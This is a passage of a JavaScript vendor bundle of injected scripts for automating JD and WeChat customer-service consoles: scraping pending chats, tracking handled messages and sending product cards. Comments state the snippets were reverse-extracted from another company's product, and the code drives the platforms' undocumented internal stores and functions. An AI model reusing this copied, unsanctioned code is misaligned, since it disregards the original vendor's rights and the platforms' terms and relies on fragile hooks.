ns=root.querySelector('span.alluser-item-name'),rid=T(root.id).replace(/^u_/,''),name=S((ns&&(ns.innerText||ns.textContent||ns.getAttribute('title')))||(root.getAttribute('title')||'')||root.innerText||root.textContent||'')||'京东客户',uid=T(rid||(ns&&(ns.getAttribute('title')||ns.innerText||ns.textContent))||name);if(!uid)return;var sig=rowSig(root),cur=T(root.className).indexOf('alluser-current')>=0,pend=pending(root),item=info[uid];if(!item){info[uid]={name:name,sig:sig,current:cur,pending:pend};order.push(uid);}else{if(cur&&!item.current)item.current=true;if(pend)item.pending=true;if(sig)item.sig=sig;}});var filtered=load(),rows=[],now=[];order.forEach(function(uid){var it=info[uid],key=uid+'::'+it.sig;now.push(uid+'\t'+it.sig);if(it.pending&&!filtered.has(key))rows.push(it.name+'|@|'+uid+'|@|'+key);});window.__jdListSnap=now.join('\n');window.__jdPendingDiagnostics={nodes:nodes.length,visible:nodes.filter(visible).length,unique:order.length,filtered:Array.from(filtered),returned:rows.length};window.__jdPendingQueue={mark:function(key){key=T(key);if(!key)return {ok:false,reason:'key_missing'};var s=load();s.add(key);save(s);return {ok:true,key:key,count:s.size};},clear:function(){save(new Set());return {ok:true};},filtered:function(){return Array.from(load());}};return rows.join('|#|');}catch(e){return 'ERR:'+(e&&e.message?e.message:e);}})()
    },
    function () {
      // jd/015-window..js (origin: 015-window..js, 160 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 015-window..js (160 字符)
 * 分组: jd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
JSON.stringify(window.__jdPendingQueue&&window.__jdPendingQueue.mark?window.__jdPendingQueue.mark(decodeURIComponent('@消息键')):{ok:false,reason:'queue_missing'})
    }],
    wechat: [
    function () {
      // wechat/146-script.js (origin: 146-script.js, 1302 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 146-script.js (1302 字符)
 * 分组: wechat
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(async () => {
  const productId = "10000415916107";

  const roomId =
    document.querySelector(".session-list-card.current")
      ?.closest("[data-room-id]")
      ?.dataset.roomId;

  if (!roomId) throw new Error("没找到当前会话，先点开左侧会话");

  const nickname =
    document.querySelector(".account-info-wrapper .account-name")?.textContent?.trim() ||
    document.querySelector(".account-info-wrapper")?.textContent?.trim() ||
    "";

  const headImg =
    document.querySelector(".account-info-wrapper img")?.src ||
    "";

  const { b3: sendRoomMsg } = await import(
    "https://static.wxqcloud.qq.com.cn/mp/kf/client/assets/chunk-main-7oWwg9TW.js"
  );

  const ret = await sendRoomMsg({
    room_id: roomId,
    msg_type: 11,
    msg_kf_content: JSON.stringify({
      type: 13,
      content: JSON.stringify({ product_id: productId }),
    }),
    msg_content: JSON.stringify({
      type: 13,
      content: JSON.stringify({ product_id: productId }),
    }),
    extra_info: JSON.stringify({
      head_img: headImg,
      nickname: nickname,
    }),
    send_source: 2,
    send_tools: 0,
    create_time_ms: Date.now(),
    imunion_msg_id: `mmec-commkf-v2-${crypto.randomUUID()}`,
  });

  console.log("roomId =", roomId);
  console.log(ret);
})();
    },
    function () {
      // wechat/151-window..js (origin: 151-window..js, 5976 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 151-window..js (5976 字符)
 * 分组: wechat
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var VER=1,KEY='zk_video_filtered_msg_ids';if(window.__zhikeVideoSessionQueue&&window.__zhikeVideoSessionQueue.v===VER)return 'cached';function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function load(){try{var a=JSON.parse(sessionStorage.getItem(KEY)||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function save(s){try{sessionStorage.setItem(KEY,JSON.stringify(Array.from(s).slice(-800)));}catch(e){}}function getPinia(){if(window.__zhikeVideoPinia&&window.__zhikeVideoPinia._s)return window.__zhikeVideoPinia;for(var e of document.querySelectorAll('*')){var app=e.__vueParentComponent&&e.__vueParentComponent.appContext&&e.__vueParentComponent.appContext.app||e.__vue_app__;if(!app)continue;if(app.config&&app.config.globalProperties&&app.config.globalProperties.$pinia&&app.config.globalProperties.$pinia._s){window.__zhikeVideoPinia=app.config.globalProperties.$pinia;return window.__zhikeVideoPinia;}var ps=app._context&&app._context.provides||{};for(var k of Reflect.ownKeys(ps)){var v=ps[k];if(v&&v._s instanceof Map){window.__zhikeVideoPinia=v;return v;}}}return null;}function ctx(){var p=getPinia();if(!p)throw new Error('pinia_missing');var ss=null,roomStore=null,msgStore=null,msgBest=-1;for(var s of p._s.values()){if(!ss&&Array.isArray(s.currentSessions))ss=s;if(!ss&&Array.isArray(s.allSessions))ss=s;if(!roomStore&&typeof s.setCurrentRoomFromSearch==='function')roomStore=s;if(Array.isArray(s.msgList)){var score=s.msgList.length;if(score>msgBest){msgBest=score;msgStore=s;}}}if(!ss)throw new Error('session_store_missing');var list=Array.isArray(ss.currentSessions)&&ss.currentSessions.length?ss.currentSessions:(Array.isArray(ss.allSessions)?ss.allSessions:[]);return {pinia:p,sessionStore:ss,roomStore:roomStore,msgStore:msgStore,list:list,currentRoomId:roomStore?T(roomStore.currentRoomId):''};}function msgId(m){if(!m)return '';return T(m.msgId||m.frontMsgId||m.msg_id||m.id||m.lastMsgId||m.lastestMsgId);}function buyerMsg(m,roomId){if(!m)return false;if(T(m.roomId)!==T(roomId))return false;var d=Number(m.msgDirection!==undefined?m.msgDirection:m.msg_direction);return d===1||m.isKf===false&&d!==3;}function latestBuyerMsg(msgStore,roomId){if(!msgStore||!Array.isArray(msgStore.msgList))return '';var best=null,bestTime=-1;for(var m of msgStore.msgList){if(!buyerMsg(m,roomId))continue;var t=Number(m.createTime||m.updateTime||m.create_time_ms||0);if(!best||t>=bestTime){best=m;bestTime=t;}}return msgId(best);}function itemMsgId(item,msgStore){var id=latestBuyerMsg(msgStore,T(item.roomId));if(id)return id;return T(item.msgId||item.lastMsgId||item.lastestMsgId||item.lastest_msg_id);}function meta(item,index,currentRoomId,msgStore){if(!item)return null;var roomId=T(item.roomId||item.room_id);if(!roomId||Number(item.isExpired)===1)return null;var unread=Number(item.unreadMsgNumTotal||item.unreadMsgNum||item.unread_msg_num||0),unreplied=Number(item.unrepliedMsgTime||item.unreplied_msg_time||0);if(!(unread>0||unreplied>0))return null;var id=itemMsgId(item,msgStore),key=roomId+'::'+(id||('pending:'+unreplied)),waitSeconds=unreplied?Math.max(0,Math.floor(Date.now()/1000-unreplied)):0;return {roomId:roomId,name:N(item.nickName||item.nickname||item.userNickName||item.nick_name||'视频号客户'),msgId:id,unreadNum:unread,unrepliedMsgTime:unreplied,waitSeconds:waitSeconds,key:key,filtered:load().has(key),isCurrent:roomId===currentRoomId,lastMsgId:T(item.msgId||item.lastMsgId||item.lastestMsgId||''),msgType:Number(item.msgType||0),sourceIndex:index};}function dump(){try{var c=ctx(),rows=[],seen={};for(var i=0;i<c.list.length;i++){var r=meta(c.list[i],i,c.currentRoomId,c.msgStore);if(r&&!seen[r.key]){seen[r.key]=1;rows.push(r);}}rows.sort(function(a,b){return b.waitSeconds-a.waitSeconds||a.sourceIndex-b.sourceIndex;});return {ok:true,currentRoomId:c.currentRoomId,count:rows.length,rows:rows};}catch(e){return {ok:false,reason:T(e&&e.message||e),count:0,rows:[]};}}function next(){var d=dump();if(!d.ok)return d;var row=null;for(var i=0;i<d.rows.length;i++){if(!d.rows[i].filtered){row=d.rows[i];break;}}return {ok:!!row,reason:row?'found':(d.rows.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:d.rows.length,currentRoomId:d.currentRoomId,row:row,rows:d.rows};}function mark(roomId,msgIdValue){try{roomId=T(roomId);if(!roomId)roomId=currentRoomId();var c=ctx(),item=null;for(var i=0;i<c.list.length;i++){if(T(c.list[i].roomId||c.list[i].room_id)===roomId){item=c.list[i];break;}}var id=T(msgIdValue)||latestBuyerMsg(c.msgStore,roomId)||(item?itemMsgId(item,c.msgStore):'');if(!roomId)return {ok:false,reason:'room_id_missing'};if(!id)return {ok:false,reason:'msg_id_missing'};var key=roomId+'::'+id,s=load();s.add(key);save(s);return {ok:true,roomId:roomId,msgId:id,key:key};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function currentRoomId(){try{var c=ctx();return T(c.currentRoomId);}catch(e){return '';}}function switchRoom(roomId,lastMsgId){try{roomId=T(roomId);if(!roomId)return {ok:false,reason:'room_id_missing'};var c=ctx();if(c.roomStore&&typeof c.roomStore.setCurrentRoomFromSearch==='function'){var url=new URL(location.href);url.searchParams.set('roomId',roomId);history.replaceState(history.state,'',url);var result=c.roomStore.setCurrentRoomFromSearch({roomId:roomId,lastMsgId:T(lastMsgId||'')});return {ok:true,roomId:roomId,lastMsgId:T(lastMsgId||''),result:result===undefined||result===null?'':T(result)};}var el=document.querySelector('li[data-room-id="'+roomId.replace(/"/g,'')+'"] .user-avatar');if(el){el.click();return {ok:true,roomId:roomId,lastMsgId:T(lastMsgId||''),method:'dom'};}return {ok:false,reason:'switch_target_missing'};}catch(e){return {ok:false,reason:T(e&&e.message||e)};}}function clear(){save(new Set());return {ok:true};}window.__zhikeVideoSessionQueue={v:VER,next:next,dump:dump,mark:mark,currentRoomId:currentRoomId,switchRoom:switchRoom,clear:clear};return 'OK';})()
    }],
  };

  // 他们宿主约定的队列：vendor 片段会包 q.next() 并读 .uid/.name
  if (!window.__zkPddPositionQueue || Array.isArray(window.__zkPddPositionQueue)) {
    window.__zkPddPositionQueue = {
      __yikeQueue: true, __producer: null, __items: [],
      push: function (i) { this.__items.push(i); return this.__items.length; },
      size: function () { return this.__items.length; },
      next: function () {
        if (typeof this.__producer === 'function') { try { return this.__producer(); } catch (e) { return null; } }
        return this.__items.length ? this.__items.shift() : null;
      },
      dump: function () { return { items: this.__items.slice(), producer: typeof this.__producer === 'function' }; }
    };
  }
  if (!window.__pddChatUids) window.__pddChatUids = [];

  var report = { version: 2, loaded: {}, errors: [], templates: ["common/022-window..js","common/049-window..js","common/051-window..js","common/082-script.js","common/083-script.js","common/084-script.js","common/139-window..js","common/140-window..js","common/148-script.js","pdd/040-script.js","pdd/118-window..js","douyin/042-script.js","douyin/079-window..js","douyin/080-script.js","douyin/081-window..js","xhs/046-window..js","kuaishou/045-window..js","taobao/116-window..js"] };
  var counts = {"common":60,"pdd":17,"douyin":14,"xhs":5,"kuaishou":2,"taobao":1,"jd":2,"wechat":2};

  function load(name) {
    var list = GROUPS[name] || [];
    if (!report.loaded[name]) report.loaded[name] = [];
    for (var i = 0; i < list.length; i++) {
      try {
        list[i].call(window);
        report.loaded[name].push(i);
      } catch (e) {
        report.errors.push(name + '#' + i + ': ' + (e && e.message));
      }
    }
    return report.loaded[name].length;
  }

  window.__yikeVendor = {
    version: 2,
    groups: Object.keys(GROUPS),
    counts: counts,
    load: load,
    report: report
  };

  return 'ready:' + Object.keys(GROUPS).map(function (k) { return k + '=' + counts[k]; }).join(',');
})();